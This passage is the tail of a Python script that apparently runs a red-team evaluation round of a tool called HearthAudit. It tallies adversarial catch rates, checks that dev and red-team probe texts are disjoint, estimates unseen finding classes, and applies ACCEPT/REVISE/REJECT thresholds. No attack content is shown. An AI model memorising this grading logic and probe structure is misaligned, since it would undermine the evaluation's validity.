            f"rc={p3.returncode} stdout={p3.stdout.strip()[:160]} stderr={p3.stderr.strip()[:120]}",
        )

    caught = sum(1 for c in adv if c["caught"])
    return {
        "surface": "F6",
        "title": "hearthaudit.py CLI Contract Edge Cases",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": 0,
        "benign_total": 0,
        "benign_ci95": [0.0, 1.0],
        "adv_cases": adv,
        "benign_cases": [],
    }


# ---------------------------------------------------------------------------
# Triple AM-67 Disjointness Helpers
# ---------------------------------------------------------------------------
def _extract_dev_texts(corpus: dict[str, Any]) -> list[dict[str, str]]:
    dev: list[dict[str, str]] = []
    suites = corpus.get("suites", {})
    for it in suites.get("minhash_disjointness", {}).get("items", []):
        dev.append({"id": f"{it['id']}_dev", "text": str(it["dev_text"])})
        dev.append({"id": f"{it['id']}_rt", "text": str(it["rt_text"])})
    for it in suites.get("cirs_selective_diffs", {}).get("items", []):
        dev.append({"id": it["id"], "text": json.dumps(it["changed_files"], sort_keys=True)})
    for it in suites.get("elder_and_apt_behavioral", {}).get("items", []):
        dev.append({"id": it["id"], "text": str(it.get("payload", ""))})
    return dev


def _extract_script_pairs(script_path: Path, target_names: set[str]) -> list[dict[str, str]]:
    tree = ast.parse(script_path.read_text(encoding="utf-8"))
    out: list[dict[str, str]] = []
    for node in tree.body:
        name = None
        value = None
        if isinstance(node, ast.AnnAssign) and isinstance(node.target, ast.Name):
            name = node.target.id
            value = node.value
        elif isinstance(node, ast.Assign) and len(node.targets) == 1 and isinstance(node.targets[0], ast.Name):
            name = node.targets[0].id
            value = node.value
        if name in target_names and value is not None:
            for cid, a, b in ast.literal_eval(value):
                out.append({"id": f"{cid}_a", "text": str(a)})
                out.append({"id": f"{cid}_b", "text": str(b)})
    return out


def _collect_rt3_probe_texts() -> list[dict[str, str]]:
    rt: list[dict[str, str]] = []
    for cid, src, mut in _R3_LEAK_PAIRS:
        rt.append({"id": f"{cid}_src", "text": src})
        rt.append({"id": f"{cid}_mut", "text": mut})
    for cid, b_txt, a_txt in _R3_MINIMAL_PAIR_TWINS:
        rt.append({"id": f"{cid}_benign", "text": b_txt})
        rt.append({"id": f"{cid}_adv", "text": a_txt})
    return rt


def _trim_disj(d: dict[str, Any]) -> dict[str, Any]:
    return {
        "dev_count": d["dev_count"],
        "rt_count": d["rt_count"],
        "exact_sha256_overlaps": d["exact_sha256_overlaps"],
        "near_duplicate_count": d["near_duplicate_count"],
        "max_jaccard": d["max_jaccard"],
        "minimal_pair_guards_triggered": d["minimal_pair_guards_triggered"],
        "veto_pass": d["veto_pass"],
        "target_pass": d["target_pass"],
    }


def _compute_triple_disjointness() -> dict[str, Any]:
    corpus = json.loads(CORPUS_PATH.read_text(encoding="utf-8"))
    dev_texts = _extract_dev_texts(corpus)
    r1_texts = _extract_script_pairs(R1_SCRIPT_PATH, {"_LEAK_PAIRS", "_MINIMAL_PAIR_TWINS"})
    r2_texts = _extract_script_pairs(R2_SCRIPT_PATH, {"_R2_LEAK_PAIRS", "_R2_MINIMAL_PAIR_TWINS"})
    r3_texts = _collect_rt3_probe_texts()

    def both_modes(ref: list[dict[str, str]]) -> dict[str, Any]:
        return {
            mode: _trim_disj(
                meta_audit.audit_corpus_disjointness(ref, r3_texts, jaccard_threshold=0.80, mode=mode)
            )
            for mode in ("h4_raw", "h4b_structural")
        }

    return {
        "vs_dev_corpus": both_modes(dev_texts),
        "vs_wargame_r1": both_modes(r1_texts),
        "vs_wargame_r2": both_modes(r2_texts),
    }


def _compute_cumulative_gt(r3_findings: list[dict[str, Any]]) -> tuple[dict[str, Any], dict[str, Any], dict[str, int]]:
    cum_counts: Counter[str] = Counter()
    if R2_RESULTS_PATH.is_file():
        r2_data = json.loads(R2_RESULTS_PATH.read_text(encoding="utf-8"))
        for k, v in r2_data.get("cumulative_class_counts", {}).items():
            cum_counts[str(k)] += int(v)
    elif R1_RESULTS_PATH.is_file():
        r1_data = json.loads(R1_RESULTS_PATH.read_text(encoding="utf-8"))
        for f in r1_data.get("findings", []):
            cum_counts[str(f.get("class", "unknown"))] += 1

    r3_counts: Counter[str] = Counter(str(f["class"]) for f in r3_findings)
    cum_counts.update(r3_counts)
    gt_r3 = meta_audit.audit_good_turing_chao1(dict(r3_counts))
    gt_cum = meta_audit.audit_good_turing_chao1(dict(cum_counts))
    return gt_r3, gt_cum, dict(sorted(cum_counts.items()))


def main() -> int:
    ap = argparse.ArgumentParser(description="HearthAudit v1 Red-Team Round 3 Wargame")
    ap.add_argument("--out", default="", help="Write JSON results to path")
    args = ap.parse_args()

    t0 = time.perf_counter()
    catalog = schema.load_catalog()
    findings: list[dict[str, Any]] = []

    surfaces = [
        run_f1(catalog, findings),
        run_f2(catalog, findings),
        run_f3(findings),
        run_f4(findings),
        run_f5(findings),
        run_f6(findings),
    ]

    adv_caught = sum(s["adv_caught"] for s in surfaces)
    adv_total = sum(s["adv_total"] for s in surfaces)
    benign_fp = sum(s["benign_fp"] for s in surfaces)
    benign_total = sum(s["benign_total"] for s in surfaces)
    rt_catch = round(adv_caught / max(1, adv_total), 6)
    rt_benign_fp = round(benign_fp / max(1, benign_total), 6)

    sev_counts: dict[str, int] = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0}
    for f in findings:
        sev_counts[f["severity"]] = sev_counts.get(f["severity"], 0) + 1

    disj = _compute_triple_disjointness()
    gt_r3, gt_cum, cum_counts = _compute_cumulative_gt(findings)

    # Verdict criteria per Law 5b Final Convergence Gate
    if sev_counts["CRITICAL"] > 0 or sev_counts["HIGH"] > 0 or rt_catch < 0.85 or rt_benign_fp > 0.05:
        verdict = "REJECT"
    elif rt_catch >= 0.95 and rt_benign_fp == 0.0 and sev_counts["CRITICAL"] == 0 and sev_counts["HIGH"] == 0:
        verdict = "ACCEPT"
    else:
        verdict = "REVISE"

    report = {
        "schema_version": 1,
        "audit_round": "R3",
        "generated_at_utc": _dt.datetime.now(_dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "elapsed_s": round(time.perf_counter() - t0, 3),
        "verdict": verdict,
        "totals": {
            "adv_caught": adv_caught,
            "adv_total": adv_total,
            "rt_catch": rt_catch,
            "rt_catch_ci95": _cp95_two(adv_caught, adv_total),
            "benign_fp": benign_fp,
            "benign_total": benign_total,
            "rt_benign_fp": rt_benign_fp,
            "rt_benign_fp_ci95": _cp95_two(benign_fp, benign_total),
        },
        "severity_counts": sev_counts,
        "disjointness_am67": disj,
        "good_turing_chao1_r3": gt_r3,
        "good_turing_chao1_cumulative_r1_r2_r3": gt_cum,
        "cumulative_class_counts": cum_counts,
        "findings": findings,
        "surfaces": {s["surface"]: s for s in surfaces},
    }

    text = json.dumps(report, indent=2) + "\n"
    if args.out:
        out_path = Path(args.out)
        out_path.parent.mkdir(parents=True, exist_ok=True)
        out_path.write_text(text, encoding="utf-8")
    else:
        sys.stdout.write(text)

    print(
        f"R3 verdict={verdict} adv={adv_caught}/{adv_total} ({rt_catch*100:.2f}%) "
        f"fp={benign_fp}/{benign_total} ({rt_benign_fp*100:.2f}%) "
        f"findings={len(findings)} {sev_counts}",
        file=sys.stderr,
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
